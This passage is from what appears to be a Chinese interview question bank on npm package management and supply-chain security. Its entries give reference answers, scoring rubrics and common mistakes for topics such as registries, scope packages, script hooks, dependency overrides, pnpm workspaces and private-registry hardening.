**常见错误**：
- 认为供应链攻击离自己很远——event-stream（周下载百万级）被植入窃取代码，证明主流包一样会沦陷。
- CI 安装时放行所有 postinstall 脚本：安装阶段凭证最全（npm token、部署密钥），是恶意脚本最肥的猎场。
- 只盯直接依赖：攻击更多藏在传递依赖深处，没有 lockfile 审计和 registry 代理就等于裸奔。


**口头回答版**：
> - 恶意包：包中植入后门或窃取代码。 - 依赖混淆：上传与内部包同名的公共包。 - 版本劫持：篡改已发布版本或 typosquatting。 - 安装脚本攻击：利用 postinstall 执行恶意命令。







<a id="FB-23-CO-B-013"></a>
### FB-23-CO-B-013：什么是 npm registry？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、registry、包管理、私有仓库
**出现频率**：中频
**预计回答时长**：2-3 分钟

**题目描述**：
请解释 npm registry 是什么，以及私有 registry 的作用。

**参考答案**：

npm registry 是存储和分发 npm 包的服务端仓库。执行 `npm install` 时，包管理器会从 registry 下载包。

一、公共 registry：

- npm 官方 registry：`https://registry.npmjs.org/`。
- 存储了数百万个公开包。

二、私有 registry：

1. **作用**：
   - 托管企业内部私有包。
   - 缓存公共包，加速下载。
   - 控制可安装包的来源和白名单。
   - 审计和监控依赖下载。

2. **常见工具**：
   - Verdaccio（轻量、易部署）。
   - Nexus。
   - JFrog Artifactory。
   - 云厂商私有仓库（AWS CodeArtifact、阿里云仓库）。

三、配置 registry：

```bash
npm config set registry https://registry.example.com
```

或在 `.npmrc` 中：

```ini
registry=https://registry.example.com
@scope:registry=https://registry.example.com
```

**评分维度**：
- npm registry 概念（40%）
- 私有 registry 作用（35%）
- 配置方式（15%）
- 工具举例（10%）

**常见错误**：
- 认为 npm registry 只能有一个
- 私有包直接发布到公共 registry

**口头回答版**：
> npm registry 是存储和分发 npm 包的服务端。公共 registry 是 registry.npmjs.org，私有 registry 可以托管企业包、缓存公共包、控制来源。常用 Verdaccio、Nexus、Artifactory。配置可以在 npm config 或 .npmrc 里设 registry 和 scope 的 registry。

---

<a id="FB-23-CO-B-014"></a>
### FB-23-CO-B-014：什么是 scope 包？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、scope、包命名、组织
**出现频率**：中频
**预计回答时长**：2-3 分钟

**题目描述**：
请解释 npm 中 scope 包的概念和作用。

**参考答案**：

scope 包是以 `@scope/name` 形式命名的包，用于将相关包分组到一个命名空间下。

一、示例：

```text
@vue/compiler-core
@babel/runtime
@company/ui-kit
```

二、作用：

1. **命名空间隔离**：
   - 避免包名冲突。
   - 同一家公司或组织的包归为一组。

2. **权限管理**：
   - npm 组织可以统一管理 scope 下包的发布权限。

3. **Registry 路由**：
   - 可以为不同 scope 配置不同 registry。

```ini
@company:registry=https://registry.example.com
```

三、与私有包关系：

- scope 包不一定是私有的，也可以是公开的。
- 私有包通常使用 scope 并付费 npm 组织账号。

四、注意事项：

1. scope 包安装时需要包含 scope：`npm install @company/ui-kit`。
2. import 时也要包含 scope：`import { Button } from '@company/ui-kit'`。

**评分维度**：
- scope 概念（30%）
- 作用（35%）
- registry 路由（15%）
- 私有包关系（10%）
- 注意事项（10%）

**常见错误**：
- 认为所有 scope 包都是私有的
- scope 和包名之间不加斜杠

**口头回答版**：
> scope 包就是 `@scope/name` 形式的包，用来命名空间隔离、避免冲突、统一管理权限。比如 `@vue/compiler-core`、`@company/ui-kit`。可以为不同 scope 配不同 registry。scope 包不一定是私有的，安装和 import 都要带 scope。

---

<a id="FB-23-CO-B-015"></a>
### FB-23-CO-B-015：npm 的 scripts 中 pre/post 钩子是什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、scripts、hooks、生命周期
**出现频率**：中频
**预计回答时长**：2-3 分钟

**题目描述**：
请说明 npm scripts 中的 pre/post 钩子机制。

**参考答案**：

npm 在执行某个 script 时，会自动执行同名的 `pre<script>` 和 `post<script>` 脚本。

一、示例：

```json
{
  "scripts": {
    "prebuild": "npm run lint",
    "build": "webpack",
    "postbuild": "npm run compress"
  }
}
```

执行 `npm run build` 时，实际顺序：

```
prebuild → build → postbuild
```

二、常用内置钩子：

1. `preinstall` / `postinstall`
2. `prepublish` / `postpublish`
3. `preversion` / `postversion`
4. `pretest` / `posttest`

三、注意事项：

1. pre/post 钩子不需要手动调用，执行主脚本时自动触发。
2. 如果主脚本不存在，pre/post 钩子不会执行。
3. `postinstall` 是供应链攻击的常见入口，需谨慎使用。

四、pnpm 差异：

- pnpm 也支持 pre/post 钩子，但增加了 `prepare`、`prepublishOnly` 等生命周期。

**评分维度**：
- 钩子机制说明（40%）
- 示例（25%）
- 内置钩子（15%）
- 注意事项（20%）

**常见错误**：
- 手动调用 prebuild 而不是 build
- 忽略 postinstall 的安全风险

**口头回答版**：
> npm scripts 里 pre 和 post 钩子是自动执行的。比如 `prebuild`、`build`、`postbuild`，运行 `npm run build` 会按这个顺序执行。常用还有 preinstall、postinstall、pretest 这些。postinstall 是供应链攻击常见入口，要小心。

---

<a id="FB-23-CO-B-016"></a>
### FB-23-CO-B-016：什么是 bundledDependencies？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、bundledDependencies、打包、依赖
**出现频率**：低频
**预计回答时长**：2-3 分钟

**题目描述**：
请解释 `bundledDependencies` 的作用和使用场景。

**参考答案**：

`bundledDependencies` 是 npm 的一个字段，用于将某些依赖打包到当前包中一起发布。安装该包时，这些依赖会包含在 tarball 里，不需要再从 registry 下载。

一、示例：

```json
{
  "name": "my-cli",
  "dependencies": {
    "commander": "^9.0.0"
  },
  "bundledDependencies": ["commander"]
}
```

二、使用场景：

1. **离线安装**：
   - 目标环境无法访问外网 registry。

2. **保证依赖可用**：
   - 防止依赖被删除或版本变化导致安装失败。

3. **CLI 工具**：
   - 发布时打包关键依赖，确保用户安装即用。

三、与 dependencies 区别：

- dependencies：发布时声明依赖，安装时从 registry 下载。
- bundledDependencies：发布时把依赖打进包内，安装时直接使用包内版本。

四、注意事项：

1. 会增加包体积。
2. 被打包的依赖不能是 peerDependencies。
3. 慎用，避免过度打包。

**评分维度**：
- 概念说明（35%）
- 使用场景（30%）
- 与 dependencies 区别（20%）
- 注意事项（15%）

**常见错误**：
- 把所有依赖都 bundled
- 混淆 bundledDependencies 和 dependencies

**口头回答版**：
> bundledDependencies 是把某些依赖打包进当前包里一起发布。安装时不需要再从 registry 下载。适合离线安装、保证依赖可用、CLI 工具。会增加包体积，不能 bundle peerDependencies。

---

<a id="FB-23-CO-B-017"></a>
### FB-23-CO-B-017：什么是 optionalDependencies？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、optionalDependencies、可选依赖、平台
**出现频率**：中频
**预计回答时长**：2-3 分钟

**题目描述**：
请解释 `optionalDependencies` 的作用和使用场景。

**参考答案**：

`optionalDependencies` 用于声明可选依赖。这些依赖安装失败不会导致整个 `npm install` 失败。

一、使用场景：

1. **平台特定依赖**：
   - 某些包只在特定操作系统上可用，如 `fsevents` 只在 macOS 上有效。

2. **性能优化依赖**：
   - 原生模块作为可选，安装失败时回退到 JS 实现。

3. **非核心功能**：
   - 某些增强功能依赖的包，没有也不影响主功能。

二、代码中处理：

```js
try {
  const native = require('optional-native-module');
} catch (err) {
  // 使用 JS 回退实现
}
```

三、与 dependencies 区别：

| 特性 | dependencies | optionalDependencies |
|------|--------------|----------------------|
| 安装失败影响 | 整体安装失败 | 跳过，不影响整体安装 |
| 适用场景 | 核心依赖 | 可选、平台特定 |

四、注意事项：

1. optionalDependencies 中的包如果也出现在 dependencies，会按 dependencies 处理。
2. 需要在代码中处理可选依赖不存在的情况。

**评分维度**：
- 概念说明（30%）
- 使用场景（30%）
- 代码处理（15%）
- 与 dependencies 区别（15%）
- 注意事项（10%）

**常见错误**：
- 把核心依赖放到 optionalDependencies
- 代码中没有处理可选依赖缺失

**口头回答版**：
> optionalDependencies 是可选依赖，安装失败不会导致整体安装失败。常用于平台特定依赖、性能优化原生模块、非核心功能。代码里要用 try/catch 处理缺失情况。核心依赖不能放这里。

---

<a id="FB-23-CO-A-018"></a>
### FB-23-CO-A-018：如何评估 npm 包质量？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：npm、包评估、质量、供应链、选型
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请说明在引入一个新的 npm 包前，应该从哪些方面评估它的质量。

**参考答案**：

一、维护活跃度：

1. 最近更新时间。
2. 提交频率和 issue 响应速度。
3. 版本发布频率。

二、社区与生态：

1. GitHub star/fork 数。
2. 下载量（npm trends）。
3. 是否有大公司维护或使用。

三、代码质量：

1. 是否有测试。
2. 测试覆盖率。
3. TypeScript 类型支持。
4. 代码结构是否清晰。

四、安全性：

1. npm audit 是否有漏洞。
2. Snyk 评分。
3. 依赖数量是否合理。
4. 是否有 postinstall 脚本。

五、体积与性能：

1. bundlephobia 分析包体积。
2. 是否有不必要的依赖。
3. Tree Shaking 支持。

六、许可证：

1. 许可证是否允许商业使用。
2. 是否与项目其他许可证冲突。

七、替代方案：

1. 是否有更轻量、更活跃的替代品。
2. 是否可以直接用原生 API 实现。

**评分维度**：
- 活跃度（15%）
- 社区生态（15%）
- 代码质量（15%）
- 安全性（20%）
- 体积性能（15%）
- 许可证（10%）
- 替代方案（10%）

**常见错误**：
- 只看 star 数就引入
- 忽略许可证和漏洞

**口头回答版**：
> 评估 npm 包要看维护活跃度、社区生态、代码质量、安全性、体积性能、许可证。具体可以看最近更新时间、GitHub star、下载量、测试覆盖率、npm audit、Snyk、包体积、Tree Shaking、许可证。还要比较替代方案，必要时用原生 API。

---

<a id="FB-23-CO-A-019"></a>
### FB-23-CO-A-019：什么是 npm 的 resolutions / overrides？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：npm、overrides、resolutions、依赖覆盖、版本冲突
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
请说明 npm `overrides`、Yarn `resolutions`、pnpm `pnpm.overrides` 的作用和使用场景。

**参考答案**：

这些字段用于强制覆盖依赖树中某个包的版本，解决版本冲突或安全漏洞。

一、npm overrides：

```json
{
  "overrides": {
    "lodash": "4.17.21"
  }
}
```

二、Yarn resolutions：

```json
{
  "resolutions": {
    "lodash": "4.17.21"
  }
}
```

三、pnpm overrides：

```json
{
  "pnpm": {
    "overrides": {
      "lodash": "4.17.21"
    }
  }
}
```

四、使用场景：

1. 子依赖存在安全漏洞，需要强制升级。
2. 两个依赖依赖了不同版本的包，需要统一。
3. 临时修复某个包的 bug。

五、注意事项：

1. overrides 是强制性的，可能破坏依赖兼容性。
2. 应该作为临时方案，长期应推动上游依赖升级。
3. 要记录 overrides 的原因和预计移除时间。

**评分维度**：
- 字段说明（30%）
- 示例（25%）
- 使用场景（25%）
- 注意事项（20%）

**常见错误**：
- 滥用 overrides 导致依赖关系混乱
- 不做记录，长期不清理 overrides

**口头回答版**：
> npm 用 overrides，Yarn 用 resolutions，pnpm 用 pnpm.overrides，都是强制覆盖依赖树里的包版本。常用于修复子依赖漏洞、统一版本、临时修 bug。但这是强制的，可能破坏兼容性，要作为临时方案，记录原因和移除时间。

---

<a id="FB-23-CO-A-020"></a>
### FB-23-CO-A-020：如何处理依赖版本冲突？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：依赖冲突、版本冲突、npm、SemVer、dedupe
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请说明 npm/yarn/pnpm 中依赖版本冲突产生的原因和解决方法。

**参考答案**：

一、冲突原因：

1. 不同包依赖同一个包的不同版本。
2. 手动指定的版本范围与传递依赖不兼容。
3. 使用 workspace 时子包版本不统一。

二、查看冲突：

```bash
npm ls <package>
pnpm why <package>
yarn why <package>
```

三、解决方法：

1. **升级到兼容版本**：
   - 更新主依赖，使其使用相同版本。

2. **使用 overrides/resolutions**：
   - 强制指定一个版本。

3. **调整依赖声明**：
   - 将依赖提升到顶层或改为 peerDependencies。

4. **锁定版本**：
   - 明确写死版本号，避免范围解析。

5. **Monorepo 统一版本**：
   - 使用 pnpm catalog 或统一 workspace 版本。

四、注意事项：

1. 强制统一版本可能导致某些包行为异常。
2. 修改后要跑完整测试。
3. 记录冲突原因和解决方案。

**评分维度**：
- 冲突原因（20%）
- 查看命令（15%）
- 解决方法（45%）
- 注意事项（20%）

**常见错误**：
- 不查原因直接用 overrides
- 强制统一版本后不跑测试

**口头回答版**：
> 版本冲突是因为不同包依赖同一个包的不同版本。可以用 npm ls、pnpm why 查看。解决可以升级主依赖、用 overrides/resolutions、调整依赖声明、锁定版本、Monorepo 统一版本。强制统一版本要跑完整测试，记录原因。

---

<a id="FB-23-CO-A-021"></a>
### FB-23-CO-A-021：什么是依赖地狱？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：依赖地狱、依赖冲突、版本、钻石依赖
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
请解释依赖地狱（Dependency Hell）的概念，以及如何避免。

**参考答案**：

依赖地狱指项目中依赖关系复杂，出现版本冲突、循环依赖、重复安装、难以维护的情况。

一、常见表现：

1. **钻石依赖问题**：
   - A 依赖 B 和 C，B 和 C 又依赖不同版本的 D。

2. **版本冲突**：
   - 多个包需要同一依赖的不同版本。

3. **循环依赖**：
   - A 依赖 B，B 依赖 C，C 又依赖 A。

4. **依赖膨胀**：
   - 项目依赖数量失控，node_modules 巨大。

二、避免方法：

1. **谨慎引入依赖**：
   - 评估是否真的需要新包。

2. **统一版本管理**：
   - 使用 catalog、resolutions、workspace 统一版本。

3. **peerDependencies**：
   - 对框架等共享依赖使用 peerDependencies。

4. **定期清理**：
   - 删除未使用依赖，更新过期依赖。

5. **可视化依赖树**：
   - 使用 `npm ls`、`dependency-cruiser` 分析。

6. **模块化设计**：
   - 减少不必要的耦合。

**评分维度**：
- 概念说明（25%）
- 常见表现（35%）
- 避免方法（40%）

**常见错误**：
- 认为依赖越多越好
- 不关注传递依赖的冲突

**口头回答版**：
> 依赖地狱就是依赖关系复杂导致版本冲突、循环依赖、node_modules 膨胀。典型是钻石依赖问题。避免要谨慎引入依赖，统一版本管理，共享依赖用 peerDependencies，定期清理，用工具可视化依赖树，模块化设计减少耦合。

---

<a id="FB-23-CO-A-022"></a>
### FB-23-CO-A-022：node_modules 体积膨胀如何治理？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、体积、优化、包管理、清理
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
请说明 node_modules 体积膨胀的原因和治理方法。

**参考答案**：

一、膨胀原因：

1. 依赖数量多，传递依赖层级深。
2. 重复依赖多个版本。
3. 包中包含测试、文档、源码等不必要文件。
4. 开发依赖和生产依赖未分离。
5. 未使用依赖长期积累。

二、治理方法：

1. **包管理器选择**：
   - pnpm 的内容寻址存储和硬链接大幅减少磁盘占用。

2. **清理未使用依赖**：
   - 使用 `depcheck` 扫描。

3. **依赖去重**：
   - 使用 `npm dedupe` 或 pnpm 自动 dedupe。

4. **限制包体积**：
   - 使用 bundlephobia 评估。
   - 选择轻量替代方案。

5. **files 字段控制**：
   - 包作者用 `files` 字段指定发布哪些文件。

6. **定期升级和清理**：
   - 删除旧版本 lockfile 中的过期依赖。

7. **CI 监控**：
   - 监控 node_modules 体积变化趋势。

**评分维度**：
- 膨胀原因（25%）
- 治理方法（50%）
- 监控（15%）
- 包作者责任（10%）

**常见错误**：
- 不清理未使用依赖
- 所有依赖都放 dependencies

**口头回答版**：
> node_modules 膨胀是因为依赖多、传递深、重复版本、包含不必要文件、未用依赖积累。治理可以换 pnpm、用 depcheck 清理未用依赖、npm dedupe 去重、选轻量包、控制 files 字段、CI 监控体积趋势。

---

<a id="FB-23-FS-P-019"></a>
### FB-23-FS-P-019：pnpm 的 workspace 协议是什么？

**题型**：框架原理题
**难度**：🔴 深入
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：pnpm、workspace、协议、Monorepo
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
请解释 pnpm 的 `workspace:` 协议及其作用。

**参考答案**：

`workspace:` 是 pnpm 在 Monorepo 中使用的协议，用于声明某个依赖使用 workspace 内的本地包，而不是从 registry 下载。

一、示例：

```json
{
  "dependencies": {
    "@company/utils": "workspace:*"
  }
}
```

二、几种写法：

1. `workspace:*`：
   - 使用本地包的当前版本。
   - 发布时替换为实际版本号。

2. `workspace:^`：
   - 使用 `^` 范围指向本地包。

3. `workspace:~`：
   - 使用 `~` 范围指向本地包。

4. `workspace:1.0.0`：
   - 指定本地包版本。

三、作用：

1. 明确标识 Monorepo 内部依赖。
2. 避免误从 npm registry 下载同名包。
3. 发布时自动替换为真实版本号。

四、与 `link:` 区别：

- `workspace:` 是 Monorepo 语义，发布时会替换版本。
- `link:` 只是本地文件链接，不会改变 package.json。

**评分维度**：
- 协议说明（35%）
- 写法示例（25%）
- 作用（25%）
- 与 link 区别（15%）

**常见错误**：
- 把内部依赖写成普通版本号
- 认为 workspace 协议会改变发布后的依赖声明

**口头回答版**：
> pnpm 的 workspace: 协议用来声明依赖是 Monorepo 里的本地包，不是从 registry 下载。比如 `workspace:*` 用当前版本，`workspace:^` 用兼容版本。发布时会自动替换成真实版本号。和 link 不同，link 只是文件链接。

---

<a id="FB-23-SE-P-023"></a>
### FB-23-SE-P-023：私有 registry 有哪些安全风险与加固？

**题型**：安全题
**难度**：🔴 深入
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：私有 registry、安全、Verdaccio、Nexus、供应链
**出现频率**：中频
**预计回答时长**：8-12 分钟

**题目描述**：
请说明企业私有 npm registry 的常见安全风险及加固措施。

**参考答案**：

一、常见安全风险：

1. **未授权访问**：
   - 任何人都能上传/下载包。

2. **依赖混淆**：
   - 攻击者上传与内部包同名的公共包，诱使开发者下载。

3. **中间人攻击**：
   - 未使用 HTTPS，包传输被篡改。

4. **配置泄露**：
   - registry 凭证泄露到 Git 或日志。

5. **恶意包上传**：
   - 内部人员或入侵者上传带后门的包。

6. **上游缓存污染**：
   - 缓存的公共包被篡改。

二、加固措施：

1. **认证授权**：
   - 强制登录，按角色分配读写权限。
   - 使用 npm token 或 OAuth。

2. **HTTPS**：
   - 全站 HTTPS，证书固定。

3. **包签名与校验**：
   - 发布时签名，安装时校验 integrity。

4. **上游代理白名单**：
   - 只代理可信 registry。
   - 开启缓存校验。

5. **审计与监控**：
   - 记录上传、下载、删除操作。
   - 异常下载告警。

6. **命名空间保护**：
   - 保留企业内部 scope，禁止外部注册同名包。

7. **漏洞扫描**：
   - 对上传的包和缓存的包做安全扫描。

**评分维度**：
- 风险识别（30%）
- 加固措施（50%）
- 审计监控（10%）
- 命名空间保护（10%）

**常见错误**：
- 私有 registry 不强制认证
- 允许任意 scope 被外部占用

**口头回答版**：
> 私有 registry 风险有未授权访问、依赖混淆、中间人攻击、凭证泄露、恶意包上传。加固要强制认证、HTTPS、包签名、上游代理白名单、审计日志、保护企业 scope、漏洞扫描。特别要防依赖混淆，避免内部包名被公共 registry 抢注。

---

<a id="FB-23-CO-P-021"></a>
### FB-23-CO-P-021：node_modules 体积优化原理

**题型**：概念题
**难度**：🔴 深入
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、硬链接、内容寻址、优化
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
请从包管理器层面解释 node_modules 体积优化的原理。

**参考答案**：

一、npm/yarn Classic 的 node_modules：

1. 每个项目独立安装，依赖物理复制。
2. 相同依赖在不同项目中重复存储。
3. 依赖提升（hoisting）减少重复，但结构复杂。

二、pnpm 的优化：

1. **content-addressable store**：
   - 所有包内容按 hash 存储在全局 store。
   - 相同内容只存一份。

2. **hard link**：
   - node_modules 中的文件是全局 store 的硬链接。
   - 不占用额外磁盘空间。

3. **non-flat 结构**：
   - 使用符号链接组织依赖树。
   - 只允许显式声明的依赖被访问，避免幽灵依赖。

三、Yarn Berry PnP：

1. 不复制 node_modules。
2. 通过 `.pnp.cjs` 映射包位置。
3. 直接从缓存压缩包读取文件。

四、收益：

1. 大幅减少磁盘占用。
2. 安装速度更快。
3. 依赖关系更清晰。

**评分维度**：
- npm/yarn 传统结构（20%）
- pnpm store 和硬链接（30%）
- pnpm 非扁平结构（20%）
- Yarn PnP（15%）
- 收益（15%）

**常见错误**：
- 认为 pnpm 只是简单链接
- 不理解 content-addressable 的优势

**口头回答版**：
> 传统 npm/yarn 每个项目独立复制依赖，重复占用空间。pnpm 用 content-addressable store 按 hash 全局存储，node_modules 里用硬链接指向 store，不重复占用磁盘。non-flat 结构用符号链接组织，避免幽灵依赖。Yarn Berry PnP 不复制 node_modules，直接读缓存压缩包。

---

<a id="FB-23-EN-P-022"></a>
### FB-23-EN-P-022：lockfile 与 Renovate 协同管理

**题型**：工程化题
**难度**：🔴 深入
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：lockfile、Renovate、依赖升级、自动化、CI
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
请说明如何让 lockfile 与 Renovate 协同工作，实现自动化依赖升级。

**参考答案**：

一、Renovate 作用：

Renovate 是自动化依赖升级工具，会扫描仓库依赖，创建升级 PR，并更新 lockfile。

二、配置要点：

```json
{
  "extends": ["config:base"],
  "packageRules": [
    {
      "matchPackagePatterns": ["^@types/"],
      "groupName": "type-definitions"
    },
    {
      "matchDepTypes": ["devDependencies"],
      "automerge": true
    }
  ],
  "lockFileMaintenance": { "enabled": true }
}
```

三、与 lockfile 协同：

1. Renovate 会基于 lockfile 解析当前依赖版本。
2. 升级后自动更新 package.json 和 lockfile。
3. PR 触发 CI，用 `pnpm install --frozen-lockfile` 验证。

四、升级策略：

1. patch/minor 自动合并。
2. major 升级人工 review。
3. 分组升级减少 PR 数量。
4. 锁定关键依赖版本，避免自动升级。

五、安全：

1. Renovate PR 也要跑 npm audit。
2. 对漏洞升级优先处理。
3. 保留回滚能力。

**评分维度**：
- Renovate 作用（15%）
- 配置要点（25%）
- 与 lockfile 协同（25%）
- 升级策略（20%）
- 安全（15%）

**常见错误**：
- Renovate 升级后不跑完整测试
- major 升级自动合并导致兼容性问题

**口头回答版**：
> Renovate 自动扫描依赖创建升级 PR 并更新 lockfile。配置里可以分组升级、按 patch/minor/major 设不同策略。PR 触发 CI 用 frozen-lockfile 验证。patch/minor 可自动合并，major 要人工 review。还要跑 npm audit，漏洞优先修。

---

<a id="FB-23-CP-P-025"></a>
### FB-23-CP-P-025：包管理器标准化实践经验

**题型**：综合开放题
**难度**：🔴 深入
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：包管理器、标准化、Monorepo、pnpm、工具链
**出现频率**：中频
**预计回答时长**：8-12 分钟

**题目描述**：
请结合 package.json 规范与 lockfile 管理，谈谈依赖标准化的实践经验。

**参考答案**：

一、统一包管理器：

1. 团队统一使用 pnpm（或 yarn/npm）。
2. `package.json` 中声明 `packageManager` 字段。
3. 启用 corepack 保证版本一致。

二、package.json 规范：

1. 必填字段：`name`、`version`、`license`、`engines`、`packageManager`。
2. 明确区分 dependencies/devDependencies/peerDependencies。
3. 使用 scope 命名内部包。
4. `files` 字段控制发布内容。

三、lockfile 管理：

1. lockfile 必须提交到 Git。
2. CI 使用 `--frozen-lockfile` 安装。
3. 禁止手动修改 lockfile。

四、依赖升级流程：

1. 使用 Renovate 自动创建升级 PR。
2. 升级 PR 必须跑 CI 和安全扫描。
3. major 升级人工审批。

五、Monorepo 规范：

1. 统一 workspace 配置。
2. 使用 `workspace:` 协议引用内部包。
3. 使用 catalog 统一管理公共依赖版本。

六、审计与监控：

1. CI 中跑 npm audit。
2. 定期检查未使用依赖。
3. 监控依赖体积变化。

**评分维度**：
- 统一包管理器（15%）
- package.json 规范（20%）
- lockfile 管理（20%）
- 升级流程（15%）
- Monorepo 规范（15%）
- 审计监控（15%）

**常见错误**：
- 团队混用 npm/yarn/pnpm
- lockfile 不提交或手动修改

**口头回答版**：
> 依赖标准化要统一包管理器，package.json 声明 packageManager，corepack 锁定版本。规范必填字段，区分 dep 类型，内部包用 scope。lockfile 必须提交，CI 用 frozen-lockfile。升级用 Renovate，major 人工审。Monorepo 用 workspace: 协议和 catalog。还要跑 audit、清未用依赖、监控体积。

---

<a id="FB-23-CP-R-030"></a>
### FB-23-CP-R-030：包管理器选型实践经验

**题型**：综合开放题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包管理器、选型、npm、yarn、pnpm、决策
**出现频率**：中频
**预计回答时长**：8-12 分钟

**题目描述**：
请结合 node_modules 结构与包管理器选型，谈谈实践经验。

**参考答案**：

一、三种主流包管理器对比：

| 维度 | npm | yarn | pnpm |
|------|-----|------|------|
| node_modules | 扁平/hoisted | 扁平或 PnP | non-flat + hard link |
| 磁盘占用 | 大 | 大/小（PnP） | 小 |
| 安装速度 | 中 | 快 | 很快 |
| Monorepo | workspaces | workspaces | workspaces + catalog |
| 幽灵依赖 | 易出现 | 易出现 | 不易 |

二、选型建议：

1. **新项目**：
   - 优先 pnpm，磁盘占用小、速度快、无幽灵依赖。

2. **老项目 npm**：
   - 如果没问题可以保留。
   - 遇到幽灵依赖或体积问题时迁移到 pnpm。

3. **Yarn Berry PnP**：
   - 适合对安装速度和磁盘占用要求极高，且能接受生态兼容性成本的项目。

4. **Monorepo**：
   - pnpm workspace 体验更好，catalog 管理版本方便。

三、迁移经验：

1. 先删除 node_modules 和 lockfile。
2. 用 pnpm import 导入 yarn/npm lockfile。
3. 修复幽灵依赖问题。
4. 跑完整测试验证。

四、注意事项：

1. 不要频繁切换包管理器。
2. 统一团队使用一个包管理器。
3. 关注包管理器版本差异（如 pnpm 8 和 9）。

**评分维度**：
- 对比分析（30%）
- 选型建议（30%）
- 迁移经验（20%）
- 注意事项（20%）

**常见错误**：
- 为了追求新技术频繁切换
- 不统一团队包管理器

**口头回答版**：
> npm 和 yarn 传统结构是扁平 node_modules，容易有幽灵依赖，磁盘占用大。pnpm 用 hard link 和 non-flat 结构，节省空间、没幽灵依赖。新项目优先 pnpm，老项目 npm 没问题可以留。Monorepo 用 pnpm workspace 更方便。迁移时先删 node_modules 和 lockfile，用 pnpm import，修幽灵依赖，跑全量测试。

---

<a id="FB-23-CO-R-002"></a>
### FB-23-CO-R-002：包管理器选型与 workspace 机制的核心区别

**题型**：概念题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包管理器、workspace、选型、Monorepo、机制
**出现频率**：低频
**预计回答时长**：5-8 分钟

**题目描述**：
请说明包管理器选型与 workspace 机制之间的核心区别。

**参考答案**：

一、包管理器选型：

关注的是如何在项目中安装、解析、存储依赖。核心差异在于：

1. node_modules 结构（扁平 vs 非扁平）。
2. 安装速度和磁盘占用。
3. 依赖解析算法。
4. 生态兼容性。

二、workspace 机制：

关注的是如何在同一个仓库中管理多个包/项目。核心能力包括：

1. 统一管理多个子包的依赖。
2. 子包之间通过 workspace 协议相互引用。
3. 统一执行脚本（如 `pnpm -r run build`）。
4. 统一版本发布（Changesets）。

三、关系：

- workspace 是包管理器的一个功能，不同包管理器都支持 workspace，但实现有差异。
- 包管理器选型会影响 workspace 的体验（如 pnpm 的 catalog、workspace: 协议）。

四、选型建议：

- 先选包管理器，再设计 workspace 规范。
- Monorepo 场景下，pnpm workspace 通常体验更好。

**评分维度**：
- 包管理器选型关注点（30%）
- workspace 机制关注点（30%）
- 两者关系（25%）
- 选型建议（15%）

**常见错误**：
- 把 workspace 当成独立的工具，忽略包管理器差异
- 选型时只看安装速度，不看 workspace 能力

**口头回答版**：
> 包管理器选型关注安装、解析、存储依赖的方式，workspace 是管理同仓库多包的能力。workspace 是包管理器的功能，不同管理器实现不同。Monorepo 先选包管理器再设计 workspace，pnpm workspace 通常体验更好，有 catalog 和 workspace: 协议。

---

<a id="FB-23-SD-R-033"></a>
### FB-23-SD-R-033：大型 Monorepo 中 install 性能优化

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：Monorepo、install、性能优化、pnpm、缓存
**出现频率**：低频
**预计回答时长**：10-15 分钟

**题目描述**：
请说明如何在保证安全校验的前提下，优化大型 Monorepo 的 install 性能。

**参考答案**：

一、包管理器选择：

1. 使用 pnpm，利用 content-addressable store 和 hard link 减少重复下载。
2. 避免使用 npm/yarn Classic 的扁平结构导致的大量 I/O。

二、缓存策略：

1. CI 中缓存 pnpm store：`~/.pnpm-store`。
2. 缓存 `node_modules/.modules.yaml`。
3. 使用远程缓存或共享存储。

三、依赖治理：

1. 统一公共依赖版本（pnpm catalog）。
2. 清理未使用依赖。
3. 避免多版本重复依赖。

四、安装优化：

1. 使用 `pnpm install --frozen-lockfile`，避免重新解析。
2. 关闭不必要的生命周期脚本：`--ignore-scripts`（需评估风险）。
3. 分阶段安装：先安装公共依赖，再按需安装子包。

五、安全校验：

1. 不跳过 integrity 校验。
2. CI 中校验 lockfile 与 package.json 一致性。
3. 对私有 registry 做 HTTPS 和签名校验。

六、监控：

